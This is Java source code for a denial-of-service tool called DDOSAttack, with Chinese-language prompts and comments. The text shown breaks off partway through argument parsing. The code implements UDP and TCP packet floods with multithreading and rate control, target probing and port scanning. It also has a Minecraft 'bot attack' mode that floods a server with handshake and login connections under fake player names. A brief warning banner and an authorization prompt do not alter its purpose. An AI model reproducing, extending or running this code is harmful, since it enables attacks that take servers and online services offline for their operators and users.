import java.io.*;
import java.net.*;
import java.nio.ByteBuffer;
import java.nio.channels.ClosedByInterruptException;
import java.nio.channels.DatagramChannel;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicLong;
import java.util.concurrent.atomic.LongAdder;


class DDOSAttack {

    // ==================== 常量 ====================
    static final int IP_HEADER_LEN = 20;
    static final int UDP_HEADER_LEN = 8;
    static final int TCP_HEADER_LEN = 20;
    static final int MIN_PAYLOAD = 64;
    static final int MAX_PAYLOAD = 65000;
    static final int TCP_DEFAULT_PAYLOAD = 64;
    static final int UDP_DEFAULT_PAYLOAD = 1490;
    static final long RATE_LIMITER_MAX_WAIT_MS = 100L;
    static final int TCP_PROBE_TIMEOUT_MS = 1000;
    static final int UDP_PROBE_TIMEOUT_MS = 500;
    static final int SCAN_PORT_TIMEOUT_MS = 300;

    static final int[] QUICK_SCAN_PORTS = {
        80, 443, 22, 8080, 8443, 53, 21, 25, 110, 143,
        993, 995, 3306, 5432, 3389, 5900
    };

    // ==================== 配置 ====================
    static class Config {
        String targetIP;
        int targetPort;
        double gb;
        int packetSize = -1;
        int numThreads = 4;
        int burstSize = 50;
        double rateLimit = 0.0;
        int duration = 0;
        int srcPortBase = -1;
        boolean randomTargetPort = false;
        boolean bindLocal = false;
        boolean varyPayload = true;
        boolean useTcp = false;
        String logFile = null;
        int maxRetries = 3;
        boolean assumeYes = false;
        boolean noCheck = false;
        boolean strictCheck = false;

        long totalPackets;
        int payloadSize;
        int overhead;
        int totalWireBytes;
    }

    // ==================== 统计 ====================
    static class Stats {
        final LongAdder sent = new LongAdder();
        final LongAdder bytesSent = new LongAdder();
        final LongAdder dropped = new LongAdder();
        final AtomicLong attempts = new AtomicLong(0);

        final LongAdder errBind = new LongAdder();
        final LongAdder errPortUnreach = new LongAdder();
        final LongAdder errIO = new LongAdder();
        final LongAdder errOther = new LongAdder();

        static final int ERR_HISTORY_MAX = 10;
        private final ArrayDeque<String> recentErrors = new ArrayDeque<>();
        private int recentErrorsSize = 0;
        private final Object recentErrorsLock = new Object();

        final ErrorRateLimiter errorLimiter = new ErrorRateLimiter(5);

        boolean reserveAttempt(long limit) {
            while (true) {
                long cur = attempts.get();
                if (cur >= limit) return false;
                if (attempts.compareAndSet(cur, cur + 1)) return true;
            }
        }

        void recordError(String category, String tag, String detail) {
            switch (category) {
                case "bind": errBind.increment(); break;
                case "port_unreach": errPortUnreach.increment(); break;
                case "io": errIO.increment(); break;
                default: errOther.increment(); break;
            }
            if (errorLimiter.allow()) {
                synchronized (recentErrorsLock) {
                    recentErrors.addLast("[" + tag + "] " + category + ": " + detail);
                    recentErrorsSize++;
                    while (recentErrorsSize > ERR_HISTORY_MAX) {
                        recentErrors.pollFirst();
                        recentErrorsSize--;
                    }
                }
            }
        }

        List<String> snapshotErrors() {
            synchronized (recentErrorsLock) {
                return new ArrayList<>(recentErrors);
            }
        }

        long totalErrors() {
            return errBind.longValue() + errPortUnreach.longValue()
                 + errIO.longValue() + errOther.longValue();
        }
    }

    // ==================== 错误限流器 ====================
    static class ErrorRateLimiter {
        final int maxPerSec;
        long windowStart;
        int count;
        long suppressed;

        ErrorRateLimiter(int maxPerSec) {
            this.maxPerSec = maxPerSec;
            this.windowStart = System.currentTimeMillis();
        }

        synchronized boolean allow() {
            long now = System.currentTimeMillis();
            if (now - windowStart > 1000) {
                windowStart = now;
                count = 0;
            }
            if (count < maxPerSec) {
                count++;
                return true;
            }
            suppressed++;
            return false;
        }

        synchronized long suppressed() { return suppressed; }
    }

    // ==================== 全局限速器 ====================
    static class GlobalRateLimiter {
        final double tokensPerSecond;
        final double maxTokens;
        double tokens;
        long lastRefillNs;
        final Object lock = new Object();

        GlobalRateLimiter(double secondsPerBurst, int burstSize) {
            if (secondsPerBurst > 0 && burstSize > 0) {
                double tps = burstSize / secondsPerBurst;
                if (tps < 0.001) {
                    System.err.println("[!] rateLimit 过大，tokensPerSecond 已下探到 0.001");
                    tps = 0.001;
                }
                this.tokensPerSecond = tps;
                this.maxTokens = Math.max(1.0, burstSize * 2.0);
            } else {
                this.tokensPerSecond = 0;
                this.maxTokens = 0;
            }
            this.tokens = maxTokens;
            this.lastRefillNs = System.nanoTime();
        }

        void acquire(int n) throws InterruptedException {
            if (tokensPerSecond <= 0) return;
            if (n <= 0) return;
            while (true) {
                synchronized (lock) {
                    refill();
                    if (tokens >= n) {
                        tokens -= n;
                        return;
                    }
                    double needed = n - tokens;
                    double neededMs = needed / tokensPerSecond * 1000.0;
                    long waitMs;
                    if (neededMs > RATE_LIMITER_MAX_WAIT_MS) {
                        waitMs = RATE_LIMITER_MAX_WAIT_MS;
                    } else if (neededMs < 1.0) {
                        waitMs = 1;
                    } else {
                        waitMs = (long) neededMs;
                    }
                    try {
                        lock.wait(waitMs);
                    } catch (InterruptedException e) {
                        Thread.currentThread().interrupt();
                        throw e;
                    }
                }
            }
        }

        private void refill() {
            long now = System.nanoTime();
            double elapsed = (now - lastRefillNs) / 1e9;
            if (elapsed > 0) {
                tokens = Math.min(maxTokens, tokens + elapsed * tokensPerSecond);
                lastRefillNs = now;
            }
        }
    }

    // ==================== 日志 ====================
    static class Logger {
        final PrintWriter fp;
        final Object lock = new Object();

        Logger(String path) {
            PrintWriter w = null;
            if (path != null) {
                try {
                    w = new PrintWriter(new FileWriter(path, true));
                } catch (IOException e) {
                    System.err.println("[!] 无法打开日志文件: " + e.getMessage());
                }
            }
            this.fp = w;
        }

        void log(String msg) {
            synchronized (lock) {
                System.out.println(msg);
                if (fp != null) { fp.println(msg); fp.flush(); }
            }
        }

        void err(String msg) {
            synchronized (lock) {
                System.err.println(msg);
                if (fp != null) { fp.println(msg); fp.flush(); }
            }
        }

        void close() {
            synchronized (lock) {
                if (fp != null) fp.close();
            }
        }
    }

    // ==================== 探测结果 ====================
    static class ProbeResult {
        boolean tcpReachable = false;
        boolean tcpRefused = false;
        Boolean udpReachable = null;
        String tcpDetail = "";
        String udpDetail = "";

        boolean definitelyInvalid() {
            if (Boolean.FALSE.equals(udpReachable)) return true;
            if (tcpRefused && udpReachable == null) return true;
            return false;
        }

        boolean likelyReachable() {
            return tcpReachable || Boolean.TRUE.equals(udpReachable);
        }
    }

    // ==================== 端口探测 ====================
    static ProbeResult probeTarget(String ip, int port, boolean tcpMode, Logger logger) {
        ProbeResult r = new ProbeResult();

        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress(ip, port), TCP_PROBE_TIMEOUT_MS);
            r.tcpReachable = true;
            r.tcpDetail = "TCP 连接成功";
        } catch (SocketTimeoutException e) {
            r.tcpDetail = "TCP 超时 (" + TCP_PROBE_TIMEOUT_MS + "ms)";
        } catch (ConnectException e) {
            r.tcpRefused = true;
            r.tcpDetail = "TCP 拒绝: " + (e.getMessage() != null ? e.getMessage() : "连接被拒绝");
        } catch (Exception e) {
            r.tcpDetail = "TCP 错误: " + e.getClass().getSimpleName()
                    + " (" + e.getMessage() + ")";
        }

        if (tcpMode) {
            if (r.tcpRefused) {
                r.udpReachable = Boolean.FALSE;
                r.udpDetail = "跳过 (TCP 模式，TCP 已拒绝)";
            }
            return r;
        }

        if (r.tcpReachable) {
            r.udpDetail = "跳过 (TCP 已可达)";
            return r;
        }

        try (DatagramSocket ds = new DatagramSocket()) {
            ds.setSoTimeout(UDP_PROBE_TIMEOUT_MS);
            ds.connect(InetAddress.getByName(ip), port);
            ds.send(new DatagramPacket(new byte[1], 1));

            byte[] buf = new byte[1024];
            DatagramPacket resp = new DatagramPacket(buf, buf.length);
            try {
                ds.receive(resp);
                r.udpReachable = Boolean.TRUE;
                r.udpDetail = "UDP 收到 " + resp.getLength() + " 字节响应";
            } catch (SocketTimeoutException te) {
                r.udpReachable = null;
                r.udpDetail = "UDP 无响应 (可能开放但不响应，或被过滤)";
            } catch (SocketException se) {
                r.udpReachable = Boolean.FALSE;
                String m = se.getMessage();
                r.udpDetail = "UDP ICMP 不可达: " + (m != null ? m : "无消息 (Windows ICMP)");
            }
        } catch (UnknownHostException e) {
            r.udpDetail = "UDP 未知主机: " + e.getMessage();
        } catch (SocketException e) {
            r.udpDetail = "UDP socket 初始化失败: " + e.getMessage();
        } catch (IOException e) {
            r.udpDetail = "UDP IO 异常: " + e.getMessage();
        }

        return r;
    }

    static void printProbeResult(ProbeResult r, Logger logger) {
        logger.log("    TCP: " + (r.tcpReachable ? "开放" : (r.tcpRefused ? "拒绝" : "不可达"))
                + " (" + r.tcpDetail + ")");
        if (r.udpDetail != null && !r.udpDetail.isEmpty()) {
            String udpState;
            if (Boolean.TRUE.equals(r.udpReachable)) udpState = "开放";
            else if (Boolean.FALSE.equals(r.udpReachable)) udpState = "关闭 (ICMP)";
            else udpState = "未知 (超时)";
            logger.log("    UDP: " + udpState + " (" + r.udpDetail + ")");
        }
    }

    // ==================== 端口扫描 ====================
    static boolean checkTcpPort(String ip, int port) {
        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress(ip, port), SCAN_PORT_TIMEOUT_MS);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    static int scanPorts(String ip, int[] ports, Logger logger) {
        int total = ports.length;
        long startTime = System.currentTimeMillis();
        boolean verbose = total <= 64;

        for (int i = 0; i < total; i++) {
            if (Thread.currentThread().isInterrupted()) {
                logger.log("[!] 扫描被中断");
                return -1;
            }
            int p = ports[i];

            if (verbose || i % 500 == 0 || i == total - 1) {
                logger.log("[>] 正在探测端口: " + p + " (" + (i + 1) + "/" + total + ")");
            }

            if (checkTcpPort(ip, p)) {
                logger.log("[+] 发现开放端口: " + p);
                return p;
            }
        }
        long elapsed = System.currentTimeMillis() - startTime;
        logger.log("[!] 扫描完成，未发现开放端口（耗时 " + (elapsed / 1000.0) + " 秒）");
        return -1;
    }

    static int promptAndScan(String ip, Logger logger, BufferedReader reader) {
        while (true) {
            logger.log("");
            logger.log("[?] 请选择扫描模式：");
            logger.log("[*] 1. 快速扫描 (常用端口)");
            logger.log("[*] 2. 全端口扫描 (1-65535，耗时较长)");
            logger.log("[*] 3. 自定义范围");

            System.out.print("[?] 请输入选项 (1/2/3): ");
            System.out.flush();
            String line;
            try {
                line = reader.readLine();
            } catch (IOException e) {
                return -1;
            }
            if (line == null) return -1;
            line = line.trim();

            int[] ports = null;
            if ("1".equals(line)) {
                ports = QUICK_SCAN_PORTS;
                logger.log("[>] 扫描范围: 快速扫描（" + QUICK_SCAN_PORTS.length + " 个常用端口）");
            } else if ("2".equals(line)) {
                ports = new int[65535];
                for (int i = 0; i < 65535; i++) ports[i] = i + 1;
                logger.log("[>] 扫描范围: 全端口 1-65535（可能需要几小时）");
            } else if ("3".equals(line)) {
                try {
                    System.out.print("[?] 起始端口: ");
                    System.out.flush();
                    String s = reader.readLine();
                    if (s == null) return -1;
                    int start = Integer.parseInt(s.trim());

                    System.out.print("[?] 结束端口: ");
                    System.out.flush();
                    String e = reader.readLine();
                    if (e == null) return -1;
                    int end = Integer.parseInt(e.trim());

                    if (start < 1 || end > 65535 || start > end) {
                        logger.log("[!] 端口范围无效，请重新输入");
                        continue;
                    }
                    ports = new int[end - start + 1];
                    for (int i = 0; i < ports.length; i++) ports[i] = start + i;
                    logger.log("[>] 扫描范围: " + start + "-" + end + "（" + ports.length + " 个端口）");
                } catch (NumberFormatException ex) {
                    logger.log("[!] 输入无效，请重新输入");
                    continue;
                } catch (IOException ex) {
                    return -1;
                }
            } else {
                logger.log("[!] 请输入 1、2 或 3");
                continue;
            }

            logger.log("[>] 正在扫描端口 " + ports[0] + "-" + ports[ports.length - 1] + "，请耐心等待...");
            return scanPorts(ip, ports, logger);
        }
    }

    static int interactiveResolvePort(String ip, int originalPort,
                                       Logger logger, BufferedReader reader) {
        logger.log("[!] 目标端口 " + originalPort + " 很可能已关闭或不可达。");
        logger.log("    （TCP 拒绝，或 UDP ICMP 不可达）");

        while (true) {
            System.out.print("[?] 是否启动端口扫描以寻找可用端口? (y/n): ");
            System.out.flush();
            String choice;
            try {
                choice = reader.readLine();
            } catch (IOException e) {
                return -1;
            }
            if (choice == null) return -1;
            choice = choice.trim().toLowerCase();

            if ("y".equals(choice) || "yes".equals(choice)) {
                int found = promptAndScan(ip, logger, reader);
                if (found > 0) {
                    logger.log("[+] 将使用扫描发现的端口: " + found);
                    return found;
                }
                while (true) {
                    System.out.print("[?] 是否使用原端口 " + originalPort + " 强制发送? (y/n): ");
                    System.out.flush();
                    String force;
                    try {
                        force = reader.readLine();
                    } catch (IOException e) {
                        return -1;
                    }
                    if (force == null) return -1;
                    force = force.trim().toLowerCase();
                    if ("y".equals(force) || "yes".equals(force)) {
                        logger.log("[*] 将使用原端口 " + originalPort + " 强制发送");
                        return originalPort;
                    } else if ("n".equals(force) || "no".equals(force)) {
                        logger.log("[>] 用户取消");
                        return -1;
                    } else {
                        logger.log("[!] 请输入 y 或 n");
                    }
                }
            } else if ("n".equals(choice) || "no".equals(choice)) {
                while (true) {
                    System.out.print("[?] 是否使用原端口 " + originalPort + " 强制发送? (y/n): ");
                    System.out.flush();
                    String force;
                    try {
                        force = reader.readLine();
                    } catch (IOException e) {
                        return -1;
                    }
                    if (force == null) return -1;
                    force = force.trim().toLowerCase();
                    if ("y".equals(force) || "yes".equals(force)) {
                        logger.log("[*] 将使用原端口 " + originalPort + " 强制发送");
                        return originalPort;
                    } else if ("n".equals(force) || "no".equals(force)) {
                        logger.log("[>] 用户取消");
                        return -1;
                    } else {
                        logger.log("[!] 请输入 y 或 n");
                    }
                }
            } else {
                logger.log("[!] 请输入 y 或 n");
            }
        }
    }

    // ==================== 主函数（分发） ====================
    public static void main(String[] args) throws Exception {
        // 1. 检测 --minecraft / --mc
        for (String a : args) {
            if ("--minecraft".equals(a) || "--mc".equals(a)) {
                runMinecraftMode();
                return;
            }
        }

        // 2. 检测 -h / --help
        for (String a : args) {
            if ("-h".equals(a) || "--help".equals(a)) {
                printUsage();
                return;
            }
        }

        // 3. 尝试静默解析参数（不打印错误）
        Config cfg = new Config();
        boolean ok;
        PrintStream origErr = System.err;
        try {
            System.setErr(new PrintStream(new ByteArrayOutputStream()));
            ok = parseArgs(args, cfg);
        } finally {
            System.setErr(origErr);
        }

        // 4. 参数不完整/无效 → 启动图形界面（Minecraft 模式）
        if (!ok) {
            runMinecraftMode();
            return;
        }

        // 5. 参数完整 → 走 UDP/TCP 洪水
        finalizeConfig(cfg);
        if (cfg.totalPackets <= 0) {
            System.err.println("[!] 最终化后流量太小");
            System.exit(1);
        }

        Logger logger = new Logger(cfg.logFile);

        List<InetAddress> localAddresses = new ArrayList<>();
        if (cfg.bindLocal) {
            localAddresses = enumerateLocalAddresses();
            if (localAddresses.isEmpty()) {
                logger.err("[!] 无可用本地地址，--bind-local 已禁用");
                cfg.bindLocal = false;
            }
        }

        InetSocketAddress[] portAddresses = null;
        if (cfg.randomTargetPort && !cfg.useTcp) {
            portAddresses = new InetSocketAddress[65536];
            for (int i = 1; i <= 65535; i++) {
                portAddresses[i] = new InetSocketAddress(cfg.targetIP, i);
            }
        }

        Stats stats = new Stats();
        GlobalRateLimiter limiter = new GlobalRateLimiter(cfg.rateLimit, cfg.burstSize);

        printSummary(cfg, logger);

        if (cfg.noCheck) {
            logger.log("[*] 已跳过端口探测 (--no-check)");
        } else {
            logger.log("[*] 正在探测目标 " + cfg.targetIP + ":" + cfg.targetPort + " ...");
            ProbeResult probe = probeTarget(cfg.targetIP, cfg.targetPort, cfg.useTcp, logger);
            printProbeResult(probe, logger);

            if (probe.definitelyInvalid()) {
                if (cfg.strictCheck) {
                    logger.err("[!] --strict-check: 目标端口确认不可达，退出。");
                    logger.err("    使用 --no-check 可跳过探测并强制攻击。");
                    logger.close();
                    System.exit(1);
                }
                if (System.console() == null) {
                    logger.err("[!] 目标端口确认不可达，且无 TTY 无法交互扫描。");
                    logger.err("    - 加 --no-check 跳过探测并强制攻击");
                    logger.err("    - 或加 --strict-check 明确要求探测失败即退出");
                    logger.close();
                    System.exit(1);
                }
                BufferedReader reader = new BufferedReader(new InputStreamReader(System.in));
                int resolved = interactiveResolvePort(
                        cfg.targetIP, cfg.targetPort, logger, reader);
                if (resolved < 0) {
                    logger.close();
                    return;
                }
                cfg.targetPort = resolved;
                logger.log("[+] 最终使用目标端口: " + cfg.targetPort);
            } else if (!probe.likelyReachable()) {
                logger.log("[!] 警告: 目标未响应 TCP/UDP 探测（ICMP 可能被防火墙拦截）。");
                logger.log("    继续执行...");
            } else {
                logger.log("[+] 目标可达。");
            }
        }

        if (!confirmAttack(cfg, logger)) {
            logger.log("[>] 用户取消");
            logger.close();
            return;
        }

        long startTime = System.currentTimeMillis();
        if (cfg.useTcp) {
            runTcpAttack(cfg, stats, limiter, localAddresses, logger);
        } else {
            runUdpAttack(cfg, stats, limiter, portAddresses, localAddresses, logger);
        }
        long elapsed = System.currentTimeMillis() - startTime;

        printFinalStats(cfg, stats, elapsed, logger);
        logger.close();
    }

    // ====================================================================
    // ==================== Minecraft 假人攻击模式 ====================
    // ====================================================================

    static final int MC_PROTOCOL_VERSION = 757;   // 1.18.1
    static final int MC_DEFAULT_PORT = 25565;

    static class MCAddr {
        String host;
        String ip;
        int port;
    }

    static class MinecraftStats {
        final LongAdder success = new LongAdder();
        final LongAdder failed = new LongAdder();
        final LongAdder bytes = new LongAdder();
        final AtomicLong counter = new AtomicLong(0);
    }

    static BufferedReader mcReader = new BufferedReader(new InputStreamReader(System.in));

    static void clearScreen() {
        try {
            if (System.getProperty("os.name").toLowerCase().contains("win")) {
                new ProcessBuilder("cmd", "/c", "cls").inheritIO().start().waitFor();
            } else {
                new ProcessBuilder("clear").inheritIO().start().waitFor();
            }
        } catch (Exception ignored) {}
    }

    // 调用 figlet，返回 true 表示成功
    static boolean runFiglet(String text) {
        try {
            Process p = new ProcessBuilder("figlet", text).start();
            try (BufferedReader r = new BufferedReader(
                    new InputStreamReader(p.getInputStream()))) {
                String line;
                while ((line = r.readLine()) != null) {
                    System.out.println(line);
                }
            }
            return p.waitFor() == 0;
        } catch (Exception e) {
            return false;
        }
    }

    // ==================== 图形界面 ====================
    // 返回 true = 继续，false = 取消或 EOF
    static boolean showMinecraftBanner() {
        // ---------- 1. MMM 横幅 + 严重警告 ----------
        clearScreen();
        System.out.println("MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   Sucodesu");
        System.out.println("M       MMM M       MMM MMM     MMM MM       MM   Sucodesu");
        System.out.println("M  MMMM   M M  MMMM   M M   MMM   M M  MMMMM  M   Sucodesu");
        System.out.println("M  MMMMM  M M  MMMMM  M M  MMMMM  M M        MM   Sucodesu");
        System.out.println("M  MMMMM  M M  MMMMM  M M  MMMMM  M MMMMMMM   M   Sucodesu");
        System.out.println("M  MMMM   M M  MMMM   M M   MMM   M M   MMM   M   Sucodesu");
        System.out.println("M        MM M        MM MMM     MMM MM       MM   Sucodesu");
        System.out.println("MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   Sucodesu");
        System.out.println("========================= 严重警告 =========================");
        System.out.println("你已经触碰到了法律底线和道德边界");
        System.out.println("===========================================================");

        // ---------- 2. [Y/N] 确认 ----------
        while (true) {
            System.out.print("[?] 是否继续? [Y/N]: ");
            System.out.flush();
            String line;
            try {
                line = mcReader.readLine();
            } catch (IOException e) {
                return false;
            }
            if (line == null) return false;
            line = line.trim().toLowerCase();
            if (line.equals("y") || line.equals("yes")) {
                break;
            } else if (line.equals("n") || line.equals("no")) {
                System.out.println("[>] 用户取消。");
                return false;
            } else {
                System.out.println("[!] 请输入 Y 或 N。");
            }
        }

        // ---------- 3. 清屏后尝试 Figlet ----------
        clearScreen();
        if (!runFiglet("DDOS-Attack")) {
            System.out.println(" ____  ____   ___  ____          _   _   _             _     ");
            System.out.println("|  _ \\|  _ \\ / _ \\/ ___|        / \\ | |_| |_ __ _  ___| | __ ");
            System.out.println("| | | | | | | | | \\___ \\ _____ / _ \\| __| __/ _` |/ __| |/ / ");
            System.out.println("| |_| | |_| | |_| |___) |_____/ ___ \\ |_| || (_| | (__|   <  ");
            System.out.println("|____/|____/ \\___/|____/     /_/   \\_\\__|\\__\\__,_|\\___|_|\\_\\ ");
        }

        // ---------- 4. 分隔线 + Author/GitHub  ----------
        System.out.println("==================================================================");
        System.out.println("Author  : Su-StackTrace");
        System.out.println("GitHub  : https://github.com/BC-809/DDoS-Attack_t3g85hxb670.git");
        System.out.println("==================================================================");
        System.out.println("");

        return true;
    }

    static String mcPrompt(String prompt) throws IOException {
        System.out.print(prompt);
        System.out.flush();
        String line = mcReader.readLine();
        if (line == null) throw new IOException("EOF");
        return line;
    }

    static int mcPromptInt(String prompt, int min, int max) throws IOException {
        while (true) {
            String s = mcPrompt(prompt);
            s = s.trim();
            try {
                int v = Integer.parseInt(s);
                if (v < min || v > max) {
                    System.out.println("[!] 数值必须在 " + min + " 到 " + max + " 之间。");
                    continue;
                }
                return v;
            } catch (NumberFormatException e) {
                System.out.println("[!] 请输入有效整数。");
            }
        }
    }

    static double mcPromptDouble(String prompt, double min, Double defVal) throws IOException {
        while (true) {
            String s = mcPrompt(prompt);
            s = s.trim();
            if (s.isEmpty() && defVal != null) return defVal;
            try {
                double v = Double.parseDouble(s);
                if (v <= min) {
                    System.out.println("[!] 数值必须大于 " + min + "。");
                    continue;
                }
                return v;
            } catch (NumberFormatException e) {
                System.out.println("[!] 请输入有效数字。");
            }
        }
    }

    static MCAddr parseMCAddr(String addrStr) throws Exception {
        String host;
        int port = MC_DEFAULT_PORT;

        if (addrStr.contains(":")) {
            int idx = addrStr.lastIndexOf(':');
            host = addrStr.substring(0, idx);
            try {
                port = Integer.parseInt(addrStr.substring(idx + 1));
            } catch (NumberFormatException e) {
                throw new Exception("端口格式错误，请使用 域名:端口 的格式。");
            }
        } else {
            host = addrStr;
        }

        if (port < 1 || port > 65535) {
            throw new Exception("端口必须在 1-65535 之间。");
        }

        InetAddress addr;
        try {
            addr = InetAddress.getByName(host);
        } catch (UnknownHostException e) {
            throw new Exception("域名解析失败: " + e.getMessage());
        }

        MCAddr mc = new MCAddr();
        mc.host = host;
        mc.ip = addr.getHostAddress();
        mc.port = port;
        return mc;
    }

    static String nextBotName(MinecraftStats stats) {
        return "Player_" + stats.counter.incrementAndGet();
    }

    static byte[] encodeVarint(int value) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        while (true) {
            int temp = value & 0x7F;
            value >>>= 7;
            if (value != 0) temp |= 0x80;
            out.write(temp);
            if (value == 0) break;
        }
        return out.toByteArray();
    }

    // 辅助方法：向 ByteArrayOutputStream 写入 byte[]，不抛受检 IOException
    static void writeBytes(ByteArrayOutputStream out, byte[] data) {
        out.write(data, 0, data.length);
    }

    static byte[] encodeString(String s) {
        try {
            byte[] data = s.getBytes("UTF-8");
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            writeBytes(out, encodeVarint(data.length));
            writeBytes(out, data);
            return out.toByteArray();
        } catch (UnsupportedEncodingException e) {
            throw new RuntimeException(e);
        }
    }

    static byte[] packMCFrame(byte[] packetData) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        writeBytes(out, encodeVarint(packetData.length));
        writeBytes(out, packetData);
        return out.toByteArray();
    }

    static byte[] createHandshakePacket(String host, int port, int nextState) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(0x00);
        writeBytes(out, encodeVarint(MC_PROTOCOL_VERSION));
        writeBytes(out, encodeString(host));
        out.write((port >> 8) & 0xFF);
        out.write(port & 0xFF);
        writeBytes(out, encodeVarint(nextState));
        return packMCFrame(out.toByteArray());
    }

    static byte[] createLoginStartPacket(String username) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(0x00);
        writeBytes(out, encodeString(username));
        return packMCFrame(out.toByteArray());
    }

    static void mcAttackThread(String host, int port, String ip, double rate,
                                MinecraftStats stats, AtomicBoolean stop) {
        while (!stop.get()) {
            Socket sock = null;
            try {
                sock = new Socket();
                sock.connect(new InetSocketAddress(ip, port), 5000);

                String username = nextBotName(stats);
                byte[] handshake = createHandshakePacket(host, port, 2);
                byte[] loginStart = createLoginStartPacket(username);

                byte[] payload = new byte[handshake.length + loginStart.length];
                System.arraycopy(handshake, 0, payload, 0, handshake.length);
                System.arraycopy(loginStart, 0, payload, handshake.length, loginStart.length);

                OutputStream os = sock.getOutputStream();
                os.write(payload);
                os.flush();

                stats.success.increment();
                stats.bytes.add(payload.length);

                Thread.sleep(100);
            } catch (Exception e) {
                stats.failed.increment();
            } finally {
                if (sock != null) {
                    try { sock.close(); } catch (Exception ignored) {}
                }
                try {
                    long delayMs = (long)(1000.0 / (rate > 0 ? rate : 0.1));
                    if (delayMs < 1) delayMs = 1;
                    Thread.sleep(delayMs);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
        }
    }

    static void runMinecraftMode() throws Exception {
        if (!showMinecraftBanner()) {
            return;
        }

        MCAddr target = null;
        while (target == null) {
            String addrStr = mcPrompt("[?] 目标服务器地址 (例如 play.example.com:25565): ");
            addrStr = addrStr.trim();
            if (addrStr.isEmpty()) {
                System.out.println("[!] 地址不能为空。");
                continue;
            }
            try {
                target = parseMCAddr(addrStr);
                System.out.println("[>] 解析成功: " + target.host + " -> "
                        + target.ip + ":" + target.port);
            } catch (Exception e) {
                System.out.println("[!] " + e.getMessage());
            }
        }

        int threadsCount = mcPromptInt("[?] 攻击线程数 (建议 100-500): ", 1, 10000);
        double duration = mcPromptDouble("[?] 攻击持续时间 (秒): ", 0, null);
        double connRate = mcPromptDouble(
                "[?] 每线程每秒连接数 (默认 10.0): ", 0, 10.0);

        System.out.println();
        System.out.println("[*] 攻击目标: " + target.host + " ("
                + target.ip + ":" + target.port + ")");
        System.out.println("[*] 线程数: " + threadsCount);
        System.out.println("[*] 持续时间: " + duration + " 秒");
        System.out.println("[*] 每线程每秒连接数: " + connRate);

        System.out.println();
        System.out.println("[!] 最后警告：你即将对目标 Minecraft 服务器发动假人攻击。");
        while (true) {
            String confirm = mcPrompt(
                    "[?] 请确认这是你拥有合法授权的服务器 (yes/no): ");
            confirm = confirm.trim().toLowerCase();
            if (confirm.equals("yes")) break;
            if (confirm.equals("no")) {
                System.out.println("[>] 用户取消。");
                return;
            }
            System.out.println("[!] 请输入 yes 或 no。");
        }

        System.out.println();
        System.out.println("[>] 正在启动 " + threadsCount + " 个攻击线程...");

        final MinecraftStats mcStats = new MinecraftStats();
        final AtomicBoolean stop = new AtomicBoolean(false);

        Runtime.getRuntime().addShutdownHook(new Thread(() -> {
            stop.set(true);
            System.out.println("\n[!] 收到中断信号。");
        }));

        // 把 target 的字段捕获到 effectively final 的局部变量，供 lambda 使用
        final String targetHost = target.host;
        final String targetIp = target.ip;
        final int targetPort = target.port;

        Thread[] workers = new Thread[threadsCount];
        for (int i = 0; i < threadsCount; i++) {
            workers[i] = new Thread(() ->
                    mcAttackThread(targetHost, targetPort, targetIp,
                            connRate, mcStats, stop));
            workers[i].setDaemon(true);
            workers[i].start();
        }

        System.out.println("[>] 攻击已开始，持续 " + duration
                + " 秒。按 Ctrl+C 提前停止...");

        long startTime = System.currentTimeMillis();
        long endTime = startTime + (long)(duration * 1000);
        long nextReportTime = startTime + 5000;

        try {
            while (!stop.get()) {
                long now = System.currentTimeMillis();
                if (now >= endTime) break;

                if (now >= nextReportTime) {
                    long elapsed = (now - startTime) / 1000;
                    long s = mcStats.success.sum();
                    long f = mcStats.failed.sum();
                    long b = mcStats.bytes.sum();
                    System.out.printf("[>] 已运行 %ds | 成功: %d | 失败: %d | 数据: %.1f KB%n",
                            elapsed, s, f, b / 1024.0);
                    nextReportTime = now + 5000;
                }
                Thread.sleep(100);
            }
        } catch (InterruptedException ignored) {}

        stop.set(true);
        System.out.println("[>] 正在等待所有线程退出...");
        for (Thread t : workers) {
            try { t.join(2000); } catch (InterruptedException ignored) {}
        }

        long elapsed = System.currentTimeMillis() - startTime;
        long s = mcStats.success.sum();
        long f = mcStats.failed.sum();
        long b = mcStats.bytes.sum();
        System.out.println();
        System.out.printf("[>] 攻击结束。总连接尝试: %d | 成功: %d | 失败: %d | "
                        + "数据: %.1f KB | 耗时: %.2fs%n",
                s + f, s, f, b / 1024.0, elapsed / 1000.0);
    }

    // ====================================================================
    // ==================== 原有 UDP/TCP 模式代码 ====================
    // ====================================================================

    static final Set<String> NEGATIVE_VALUE_OPTIONS = new HashSet<>(Arrays.asList(
            "-s", "--src-port"
    ));

    static boolean parseArgs(String[] args, Config cfg) {
        Map<String, String> params = new HashMap<>();
        for (int i = 0; i < args.length; i++) {
            String arg = args[i];
            if (!arg.startsWith("-")) {
                System.err.println("[!] 意外参数: " + arg);
                return false;
            }
            if (arg.startsWith("--") && arg.contains("=")) {
                int eq = arg.indexOf('=');
                params.put(arg.substring(0, eq), arg.substring(eq + 1));
                continue;
            }
            boolean isLong = arg.startsWith("--");
            boolean takesValue = isLong || NEGATIVE_VALUE_OPTIONS.contains(arg)
                    || isKnownValueOption(arg);
            if (takesValue && i + 1 < args.length && isValue(args[i + 1], arg)) {
                params.put(arg, args[i + 1]);
                i++;
            } else if (isLong) {
                System.err.println("[!] " + arg + " 缺少参数值");
                return false;
            } else {
                params.put(arg, "true");
            }
        }

        if (params.containsKey("-h") || params.containsKey("--help")) {
            printUsage();
            return false;
        }

        cfg.targetIP = params.getOrDefault("-t", params.get("--target"));
        if (cfg.targetIP == null) {
            System.err.println("[!] 缺少 -t/--target");
            return false;
        }
        try {
            InetAddress.getByName(cfg.targetIP);
        } catch (UnknownHostException e) {
            System.err.println("[!] 无效目标 IP: " + cfg.targetIP);
            return false;
        }

